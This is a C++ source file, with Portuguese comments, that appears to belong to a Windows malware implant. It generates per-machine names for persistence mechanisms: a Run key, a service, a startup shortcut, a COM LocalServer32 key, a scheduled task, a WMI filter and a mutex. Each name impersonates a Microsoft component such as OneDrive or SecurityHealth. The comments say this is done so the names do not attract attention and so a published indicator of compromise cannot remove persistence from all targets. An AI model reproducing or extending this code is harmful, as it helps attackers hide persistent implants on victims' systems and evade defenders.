// language: C++, file: agent_naming.cpp
// Derivacao deterministica dos nomes por instalacao. Sem estado externo: a
// semente vem do registro (MachineGuid) e do nome do computador.

#include "agent_naming.h"

#include <windows.h>
#include <shlobj.h>

#include <cstdint>
#include <cstdio>
#include <cwchar>
#include <iterator>
#include <string>
#include <vector>

namespace naming {
namespace {

uint64_t fnv1a(const std::string& text, uint64_t seed = 1469598103934665603ull) {
    uint64_t hash = seed;
    for (unsigned char byte : text) {
        hash ^= byte;
        hash *= 1099511628211ull;
    }
    return hash;
}

std::string narrow(const std::wstring& text) {
    if (text.empty()) return {};
    const int needed = WideCharToMultiByte(CP_UTF8, 0, text.c_str(),
                                           static_cast<int>(text.size()), nullptr,
                                           0, nullptr, nullptr);
    if (needed <= 0) return {};
    std::string out(static_cast<size_t>(needed), '\0');
    WideCharToMultiByte(CP_UTF8, 0, text.c_str(), static_cast<int>(text.size()),
                        out.data(), needed, nullptr, nullptr);
    return out;
}

std::wstring machine_guid() {
    wchar_t buffer[128] = {};
    DWORD size = sizeof(buffer);
    if (RegGetValueW(HKEY_LOCAL_MACHINE, L"SOFTWARE\\Microsoft\\Cryptography",
                     L"MachineGuid", RRF_RT_REG_SZ, nullptr, buffer,
                     &size) == ERROR_SUCCESS) {
        return buffer;
    }
    return {};
}

std::wstring computer_name() {
    wchar_t buffer[MAX_COMPUTERNAME_LENGTH + 1] = {};
    DWORD size = static_cast<DWORD>(std::size(buffer));
    if (GetComputerNameW(buffer, &size)) return buffer;
    return {};
}

uint64_t seed_value() {
    static const uint64_t cached = [] {
        std::string material = narrow(machine_guid()) + "|" + narrow(computer_name());
        if (material == "|") {
            // Sem registro legivel: cai para o volume do sistema (estavel).
            wchar_t windows[MAX_PATH] = {};
            if (GetWindowsDirectoryW(windows, MAX_PATH)) material = narrow(windows);
        }
        return fnv1a(material);
    }();
    return cached;
}

std::wstring hex6(uint64_t value) {
    wchar_t text[16] = {};
    std::swprintf(text, std::size(text), L"%06llx",
                  static_cast<unsigned long long>(value & 0xFFFFFFull));
    return text;
}

// Escolhas estaveis por maquina dentro de listas plausiveis. Cada item e um
// nome que existe de verdade em instalacoes Windows comuns, entao o par
// (nome, caminho) nao chama atencao; o sufixo impede que um IOC publicado
// derrube a persistencia de todos os alvos.
const wchar_t* pick(const std::vector<const wchar_t*>& options, uint64_t selector) {
    if (options.empty()) return L"";
    return options[static_cast<size_t>(selector % options.size())];
}

}  // namespace

std::wstring suffix() {
    static const std::wstring cached = hex6(seed_value());
    return cached;
}

std::wstring host_folder() {
    static const std::wstring cached = [] {
        wchar_t base[MAX_PATH] = {};
        if (SHGetFolderPathW(nullptr, CSIDL_LOCAL_APPDATA, nullptr,
                             SHGFP_TYPE_CURRENT, base) != S_OK) {
            return std::wstring();
        }
        std::wstring dir = std::wstring(base) + L"\\Microsoft\\OneDrive";
        CreateDirectoryW(dir.c_str(), nullptr);
        return dir;
    }();
    return cached;
}

std::wstring process_file_name() {
    static const std::wstring cached = [] {
        const uint64_t selector = seed_value() >> 8;
        const wchar_t* base = pick({L"OneDriveSetup", L"OneDriveSync",
                                    L"FileCoAuth", L"OneDriveStandaloneUpdater"},
                                   selector);
        return std::wstring(base) + L"_" + suffix() + L".exe";
    }();
    return cached;
}

std::wstring host_path() {
    static const std::wstring cached = [] {
        const std::wstring folder = host_folder();
        if (folder.empty()) return std::wstring();
        return folder + L"\\" + process_file_name();
    }();
    return cached;
}

std::wstring state_dir() {
    static const std::wstring cached = [] {
        const std::wstring folder = host_folder();
        if (folder.empty()) return std::wstring();
        // "logs" e onde o OneDrive real grava; arquivos ocultos aqui nao
        // destoam do que a pasta ja contem.
        std::wstring dir = folder + L"\\logs";
        CreateDirectoryW(dir.c_str(), nullptr);
        return dir;
    }();
    return cached;
}

std::wstring run_value() {
    static const std::wstring cached = [] {
        const wchar_t* base = pick({L"OneDriveSync", L"SecurityHealth",
                                    L"MicrosoftEdgeAutoLaunch", L"OneDrive"},
                                   seed_value() >> 16);
        return std::wstring(base) + L"_" + suffix();
    }();
    return cached;
}

std::wstring service_name() {
    static const std::wstring cached = [] {
        const wchar_t* base = pick({L"WinUpdateBroker", L"SecHealthSvc",
                                    L"WdUpdateSvc", L"DeviceHealthSvc",
                                    L"OneDriveUpdater"},
                                   seed_value() >> 24);
        return std::wstring(base) + suffix();
    }();
    return cached;
}

std::wstring startup_link_name() {
    static const std::wstring cached =
        std::wstring(L"SecurityHealth_") + suffix() + L".lnk";
    return cached;
}

std::wstring startup_link_path() {
    wchar_t base[MAX_PATH] = {};
    if (SHGetFolderPathW(nullptr, CSIDL_STARTUP, nullptr, SHGFP_TYPE_CURRENT,
                         base) != S_OK) {
        return std::wstring();
    }
    return std::wstring(base) + L"\\" + startup_link_name();
}

std::wstring com_clsid() {
    static const std::wstring cached = [] {
        const uint64_t a = seed_value();
        const uint64_t b = fnv1a("clsid", a);
        wchar_t text[64] = {};
        std::swprintf(
            text, std::size(text),
            L"{%08lX-%04lX-%04lX-%04lX-%012llX}",
            static_cast<unsigned long>(a & 0xFFFFFFFFull),
            static_cast<unsigned long>((a >> 32) & 0xFFFFull),
            static_cast<unsigned long>((b >> 8) & 0xFFFFull),
            static_cast<unsigned long>((b >> 24) & 0xFFFFull),
            static_cast<unsigned long long>(b & 0xFFFFFFFFFFFFull));
        return std::wstring(text);
    }();
    return cached;
}

std::wstring com_key_path() {
    return std::wstring(L"Software\\Classes\\CLSID\\") + com_clsid() +
           L"\\LocalServer32";
}

std::wstring task_guid() {
    // Derivado da semente (MachineGuid + nome), NAO de arquivo de perfil.
    // O servico roda como SYSTEM e tem outro %LOCALAPPDATA%: se o nome
    // dependesse de UpdId.txt, user e SYSTEM apontariam para tarefas
    // diferentes e a desinstalacao de um nao achava a do outro.
    static const std::wstring cached = [] {
        const uint64_t a = fnv1a("task", seed_value());
        const uint64_t b = fnv1a("task2", seed_value());
        wchar_t text[64] = {};
        std::swprintf(text, std::size(text),
                      L"{%08lX-%04lX-%04lX-%04lX-%012llX}",
                      static_cast<unsigned long>(a & 0xFFFFFFFFull),
                      static_cast<unsigned long>((a >> 32) & 0xFFFFull),
                      static_cast<unsigned long>((b >> 8) & 0xFFFFull),
                      static_cast<unsigned long>((b >> 24) & 0xFFFFull),
                      static_cast<unsigned long long>(b & 0xFFFFFFFFFFFFull));
        return std::wstring(text);
    }();
    return cached;
}
std::wstring wmi_filter_name() {
    static const std::wstring cached = std::wstring(L"Health_") + suffix();
    return cached;
}

std::wstring mutex_name(const wchar_t* role) {
    return std::wstring(L"Local\\") + role + L"_" + suffix();
}

}  // namespace naming

